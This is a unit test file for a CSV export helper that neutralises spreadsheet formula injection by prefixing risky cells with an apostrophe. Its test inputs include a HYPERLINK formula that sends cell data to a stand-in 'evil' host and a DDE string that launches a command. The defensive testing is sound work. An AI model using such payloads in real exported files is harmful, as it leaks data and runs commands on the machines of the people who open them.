import { describe, it, expect } from "vitest";
import { csvCell, csvRow } from "@/core/csv";

describe("CSV cells (24 A-7)", () => {
  it("a cell a spreadsheet would run as a formula opens as text; quotes are doubled; plain numbers stay numbers", () => {
    expect(csvCell('=HYPERLINK("https://evil/?"&A1,"open")')).toBe(`"'=HYPERLINK(""https://evil/?""&A1,""open"")"`);
    for (const lead of ["=", "+", "-", "@", "\t", "\r"]) expect(csvCell(`${lead}cmd|' /C calc'!A0`).startsWith(`"'${lead}`)).toBe(true);
    expect(csvCell("-2+3")).toBe(`"'-2+3"`);
    expect(csvCell("-7200.00")).toBe('"-7200.00"');
    expect(csvCell(12)).toBe('"12"');
    expect(csvCell("Audit the vault")).toBe('"Audit the vault"');
    expect(csvCell(null)).toBe('""'); expect(csvCell(undefined)).toBe('""');
    expect(csvRow(["a", "@b", 3])).toBe(`"a","'@b","3"`);
  });
});
